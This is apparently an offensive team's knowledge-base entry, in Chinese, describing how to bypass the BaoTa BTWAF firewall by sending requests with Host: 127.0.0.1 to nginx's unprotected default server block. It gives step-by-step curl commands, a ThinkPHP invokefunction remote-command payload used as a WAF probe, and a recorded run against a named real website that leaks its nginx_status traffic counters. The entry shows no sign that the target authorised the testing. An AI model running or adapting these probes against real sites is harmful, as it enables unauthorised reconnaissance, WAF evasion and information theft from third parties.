# 宝塔 WAF 覆盖盲区：nginx default_server（宝塔默认站点）不受 BTWAF 管辖

## 核心结论

- 宝塔（BTWAF）的拦截规则是**按 server 块 include** 进各业务 vhost 的 nginx 配置的；80/443 的 `default_server`（宝塔默认装站生成的「站点创建成功」/「没有找到站点」页）**没有挂 WAF 段**。
- 于是 `Host: 127.0.0.1`（或任意不存在的 Host）落到默认块时，**任意 WAF 必拦 payload 原样透传**，既不出 403 也不出 1200B「网站防火墙」页。
- 但该块的 docroot 是 nginx 自带 `html/` 目录，**没有 PHP handler**：能读的只有静态文件与 stub_status，**不能据此拿到命令执行**（同批实测 8 个 PHP/应用路径全部为 548B nginx 原生 404）。所以这是一个「没有防守、但也没有资产」的空地。
- 实际产出：stub_status 计数泄露（连接数/累计 accepts/requests，量级可推断流量与压测时机）+ 默认站存在性确认。影响定级 low。stub_status 的完整读取 PoC 见 **KB#486**（Host: 127.0.0.1 → 宝塔默认站点 → /nginx_status，CDN 边缘与源站直连两信道），本条只沉淀 WAF 覆盖边界判据与阴性收口。

## 前置条件

1. 目标 nginx 存在 `default_server`（宝塔默认装站通常写在 `/www/server/panel/vhost/nginx/0.default.conf`，80 端口首选块）。
2. **能控制 Host 头**：
   - 直连源站 IP：直接 `-H 'Host: 127.0.0.1'` 即可；
   - 经第三方显式 HTTP 网关 / 代理池：**必须加 `curl --proxytunnel`**。否则网关按 URL 里的域名重写 Host，实测会恒返回业务页/403 而看不出 Host 分叉（这是本类目标第一大假阴性来源）。
3. 目标可能对默认出口空回复，需可换出口节点。
4. 有 CDN 时对边缘 IP 用 `--resolve`，SNI/URL 保持真实域名，只改 Host 头。

## 判据（三步，缺一不可）

### ① Host 分叉成立
同一路径、只改 Host，响应体积/内容必须显著不同：

```bash
T='<对外域名>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --http1.1 --noproxy '*' -m 25 -A "$UA")
# 经显式网关时：C=(curl -sS -k --http1.1 --proxytunnel --noproxy <gw-host> -x http://<gw-user>:<gw-pass>@<gw-host>:<port> -m 25 -A "$UA")

"${C[@]}" -o b1 -w 'real %{http_code}|%{size_download}\n' -H "Host: $T"        "http://$T/"
"${C[@]}" -o b2 -w 'def  %{http_code}|%{size_download}\n' -H "Host: 127.0.0.1" "http://$T/"
md5sum b1 b2
```

### ② 确认落在 nginx 默认块（而非应用自定义 404）
```bash
"${C[@]}"             -H "Host: 127.0.0.1" "http://$T/nginx_status"   # 200 + "Active connections:"
"${C[@]}" -o /dev/null -w '%{http_code}|%{size_download}\n' -H "Host: 127.0.0.1" "http://$T/50x.html"  # 200|497B nginx 官方 Error 页
"${C[@]}" -o /dev/null -w '%{http_code}|%{size_download}\n' -H "Host: 127.0.0.1" "http://$T/index.php" # 404|548B nginx 原生
"${C[@]}" -o /dev/null -w '%{http_code}|%{size_download}\n' -H "Host: $T"         "http://$T/index.php" # 200 应用首页（正控）
```
`/50x.html` 是 nginx 官方页（正文含 "An error occurred." / "Faithfully yours, nginx."），可作为「这是 nginx 自带默认站、不是应用自定义页」的决定性旁证。

### ③ WAF 覆盖差分（本条核心）
拿一条**该站真实 Host 下必被拦**的 payload，同一请求只改 Host：

```bash
P='?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1]=id'
"${C[@]}" -o w1 -w 'real-host %{http_code}|%{size_download}\n' -H "Host: $T"        "http://$T/index.php$P"
"${C[@]}" -o w2 -w 'def-host  %{http_code}|%{size_download}\n' -H "Host: 127.0.0.1" "http://$T/index.php$P"
md5sum w1 w2
```

| Host | 期望 | 含义 |
|---|---|---|
| `$T` / 任意真实子域 | `403 \| 1200B`，正文「网站防火墙」 | 业务 server 块挂了 WAF，规则生效 |
| `127.0.0.1` | `404 \| 548B`（nginx 原生，md5 与随机不存在路径一致） | 默认块**没有 WAF**，payload 原样透传到 nginx |

两组状态码/体积互斥 ⇒ 「宝塔 WAF 按 server 块加载、默认块是覆盖盲区」成立。
只要默认块仍是 403|1200B，说明该站是全局层 WAF 或没有 default_server，本判据不适用。

## 阴性收口（省额度，别在这条线上继续打）

- 默认块**无 PHP handler**：`/index.php`、`/phpinfo.php`、`/admin.php` 等 8 个 PHP/应用路径全部为 548B nginx 原生 404。
- 只有 GET/HEAD 有输出，非 GET/HEAD 一律 405；无 DAV/PUT 写面。
- 因此「Host 路由绕 WAF → 打 PHP 应用 → RCE」这条路线在本类目标上**封盘**；不要因为「WAF 不拦了」就误判为攻击面扩大。
- 本类目标的真实结论就是 low：匿名可读 nginx 累计 accepts/handled/requests 与当前连接数，可用于推断流量规模与压测时机，无凭据、无数据读取、无命令执行。

## 失败/误判的常见原因

1. **显式代理没加 `--proxytunnel`** → 网关按 URL 域名重写 Host，真实 Host 与 127.0.0.1 结果完全一样，误判「无 default_server」。先用 httpbin/echo 类端点回显确认 Host 头真的被送到目标。
2. **只按 SNI 分流** → 改 Host 无效果，两个 Host 逐字节相同。
3. **默认块没开 stub_status** → `/nginx_status` 404/548B，但 WAF 差分仍可成立（判据③不依赖 stub_status）。
4. **平台 mitm / 本地 HTTP 代理二次分流** → 会改 Host 或改写响应，必须 `--noproxy '*'`。
5. **把 403|1200B 当成「应用存在该路径」** → 它只是 WAF 拦截页，与漏洞存在性无关。

## 实测实例（原始记录）

目标 `http://www.zheyke.com`（源站 `<origin-ip>`，2026-11-13 01:03~01:20 UTC，curl 8.x 经第三方网关 + `--proxytunnel`）：

- `Host: 127.0.0.1` GET `/nginx_status` → `200 | 115B`，`Active connections: 9 / server accepts handled requests / 1092402 1092402 1621020 / Reading: 0 Writing: 1 Waiting: 8`（两次独立网关复现）
- `Host: 127.0.0.1` GET `/50x.html` → `200 | 497B | md5 5a719a7934`（两次复现 md5 一致）
- `Host: 127.0.0.1` GET `/index.php` → `404 | 548B | md5 370e16c3b7`（nginx 原生）
- `Host: www.<target>` GET `/index.php` → `200 | 62418B`（应用首页）
- `Host: www.<target>` GET `/nginx_status` → `404 | 520B`（应用自定义 404，非 stub_status）
- 必拦 payload：`Host: 127.0.0.1` → `404 | 548B | md5 370e16c3b7`；`Host: www.<target>` / `<target>` / `a.<target>` → `403 | 1200B | md5 032e687553`「网站防火墙」